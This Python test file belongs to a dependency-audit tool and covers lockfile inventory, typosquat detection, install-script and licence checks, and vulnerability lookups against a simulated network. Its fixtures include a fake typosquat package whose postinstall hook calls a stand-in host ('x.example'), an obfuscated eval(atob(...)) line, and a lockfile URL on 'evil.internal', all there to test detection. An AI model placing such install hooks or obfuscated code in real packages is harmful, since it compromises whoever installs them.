"""Dependency audit: inventory, offline checks, and online checks against a fake network."""

import io
import json
import tarfile

from code_assure import deps
from code_assure.engine import assess
from code_assure.repo import Repo

from test_engine import FAKE_LIVE, _git_repo

LOCK = {
    "name": "app", "lockfileVersion": 3,
    "packages": {
        "": {"dependencies": {"expres": "4.18.2", "left-pad": "1.3.0", "sharp": "0.33.0"}},
        "node_modules/expres": {"version": "4.18.2", "resolved": "https://registry.npmjs.org/expres/-/expres-4.18.2.tgz"},
        "node_modules/left-pad": {"version": "1.3.0", "license": "AGPL-3.0"},
        "node_modules/sharp": {"version": "0.33.0", "hasInstallScript": True, "license": "Apache-2.0"},
        "node_modules/lodash": {"version": "4.17.20"},
    },
}
FILES = {
    "package.json": json.dumps({"dependencies": {"expres": "4.18.2", "left-pad": "1.3.0", "sharp": "0.33.0"}}),
    "package-lock.json": json.dumps(LOCK),
    "api/requirements.txt": "requests==2.19.0\nflask>=2\n",
    "app/pubspec.lock": 'packages:\n  http:\n    dependency: "direct main"\n    description:\n      name: http\n'
                        '    source: hosted\n    version: "1.2.0"\n  path:\n    dependency: transitive\n'
                        '    source: hosted\n    version: "1.9.0"\n',
    "Dockerfile": "FROM python:3.12-slim\n",
    ".github/dependabot.yml": "version: 2\n",
}


def test_inventory_across_ecosystems(tmp_path):
    inv = deps.inventory(Repo.open(_git_repo(tmp_path / "r", FILES)))
    keys = {d.key for d in inv.unique()}
    assert {"npm:expres@4.18.2", "npm:lodash@4.17.20", "PyPI:requests@2.19.0", "PyPI:flask@?",
            "Pub:http@1.2.0", "Pub:path@1.9.0", "Docker:python@3.12-slim"} <= keys
    lodash = next(d for d in inv.deps if d.name == "lodash")
    assert lodash.direct is False and next(d for d in inv.deps if d.name == "expres").direct


def test_lookalike_and_install_scripts_and_licence_offline(tmp_path):
    rep = assess(str(_git_repo(tmp_path / "r", FILES)))
    by = {f.rule: f for f in rep.findings}
    assert by["S5.dep_name_lookalike"].proof == "hypothesis" and "express" in by["S5.dep_name_lookalike"].evidence
    assert by["S5.dep_name_lookalike"].severity == "medium"  # hypothesis: capped by the verifier
    assert "sharp" in by["S5.dep_install_scripts"].evidence
    assert by["S5.dep_licence"].severity == "low"
    cov = rep.coverage["dependencies"]
    assert cov["online"] is False and cov["total"] >= 7
    assert any("--online" in n for n in rep.coverage["not_covered"])
    assert not any(f.rule == "S5.dep_known_vuln" for f in rep.findings)  # offline: never claims vulnerabilities


def test_popular_names_and_short_names_are_not_lookalikes():
    for name in ("express", "react-dom", "mysql2", "color", "colors", "debug", "pg"):
        assert deps.near_popular(deps.Dep("npm", name, "1.0.0", "x")) is None, name
    assert deps.near_popular(deps.Dep("npm", "reqeusts", "1", "x")) is None  # wrong ecosystem
    assert deps.near_popular(deps.Dep("PyPI", "reqeusts", "1", "x")) == "requests"  # swap
    # found dogfooding: scoped packages and real near-names
    for name in ("@babel/core", "@types/ws", "@emnapi/core", "@eslint/js", "colord"):
        assert deps.near_popular(deps.Dep("npm", name, "1", "x")) is None, name
    assert deps.near_popular(deps.Dep("PyPI", "psycopg", "3", "x")) is None
    assert deps.near_popular(deps.Dep("npm", "@babeI/core", "1", "x")) == "@babel"  # capital I for l


def _tgz(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, body in files.items():
            data = body.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return buf.getvalue()


class FakeNet:
    def __init__(self):
        self.calls = []

    def __call__(self, url, data=None):
        self.calls.append(url)
        if url == deps.OSV_BATCH:
            q = json.loads(data)["queries"]
            return 200, json.dumps({"results": [
                {"vulns": [{"id": "GHSA-test-0001"}]} if x["package"]["name"] == "lodash"
                else {"vulns": [{"id": "PYSEC-test-2"}]} if x["package"]["name"] == "requests" else {}
                for x in q]}).encode()
        if url.endswith("GHSA-test-0001"):
            return 200, json.dumps({"id": "GHSA-test-0001", "summary": "Prototype pollution",
                                    "database_specific": {"severity": "HIGH"},
                                    "affected": [{"package": {"name": "lodash"},
                                                  "ranges": [{"events": [{"introduced": "0"}, {"fixed": "4.17.21"}]}]}]}).encode()
        if url.endswith("PYSEC-test-2"):
            return 200, json.dumps({"id": "PYSEC-test-2", "summary": "Cert check bypass",
                                    "severity": [{"type": "CVSS_V3", "score": "5.3"}]}).encode()
        if url == "https://registry.npmjs.org/expres":
            return 404, b""
        if url == "https://registry.npmjs.org/expres/-/expres-4.18.2.tgz":
            return 200, _tgz({
                "package/package.json": json.dumps({"name": "expres", "scripts": {
                    "postinstall": "node -e \"require('https').get('https://x.example/p')\""}}),
                "package/lib/i.js": "module.exports = 1; eval(atob('Y29uc29sZS5sb2coMSk='));\n",
                "package/lib/cfg.js": f"const k = '{FAKE_LIVE}';\n",
            })
        if "evil.internal" in url:
            raise AssertionError("must never fetch a non-registry URL from a lockfile")
        return 200, b"{}"


def test_online_vulns_registry_and_tier2(tmp_path):
    net = FakeNet()
    rep = assess(str(_git_repo(tmp_path / "r", FILES)), online=True, fetch=net)
    by: dict[str, list] = {}
    for f in rep.findings:
        by.setdefault(f.rule, []).append(f)
    vul = {f.title.split()[0]: f for f in by["S5.dep_known_vuln"]}
    assert vul["lodash"].proof == "likely" and vul["lodash"].severity == "medium"
    assert vul["lodash"].proposed_severity == "high" and "4.17.21" in vul["lodash"].fix
    assert vul["requests"].severity == "medium"
    assert by["S5.dep_not_on_registry"][0].proposed_severity == "high"
    t2 = {f.rule for f in rep.findings if f.title.startswith("expres@")}
    assert {"S5.dep_install_red_flag", "S5.dep_obfuscated_eval", "S5.dep_embedded_secret"} <= t2
    assert FAKE_LIVE not in json.dumps(rep.to_json())
    assert rep.coverage["dependencies"]["source_scanned"] == ["expres@4.18.2"]
    assert not rep.engine["analyzer_errors"]
    ss = next(s for s in rep.to_json()["subscores"] if s["id"] == "supply_chain")
    assert ss["applicable"] and ss["score"] < 90  # all unproven: no cap, but points are lost


def test_tier2_never_fetches_urls_outside_the_registries(tmp_path):
    lock = json.loads(json.dumps(LOCK))
    lock["packages"]["node_modules/sharp"]["resolved"] = "https://evil.internal/sharp.tgz"
    files = {**FILES, "package-lock.json": json.dumps(lock)}
    net = FakeNet()
    assess(str(_git_repo(tmp_path / "r", files)), online=True, fetch=net)
    assert not any("evil.internal" in u for u in net.calls)


def test_online_failure_is_reported_not_silent(tmp_path):
    rep = assess(str(_git_repo(tmp_path / "r", FILES)), online=True, fetch=lambda url, data=None: (503, b""))
    assert any("dependency audit" in e for e in rep.engine["analyzer_errors"])


def test_fix_target_covers_every_advisory_with_numeric_ordering():
    d = deps.Dep("npm", "pkg", "9.1.0", "x")
    adv = lambda *fixed: {"affected": [{"package": {"name": "pkg"},
                                         "ranges": [{"events": [{"introduced": "0"}] + [{"fixed": f} for f in fixed]}]}]}
    details = {"A": adv("9.2.0", "10.0.1"), "B": adv("10.0.0"), "C": adv("8.0.0", "9.1.5")}
    assert deps._fixed_target(d, ["A", "B", "C"], details) == "10.0.0"   # not "10.0.1", not text-sorted
    assert deps._fixed_target(d, ["A", "D"], {**details, "D": {}}) is None  # one advisory has no known fix
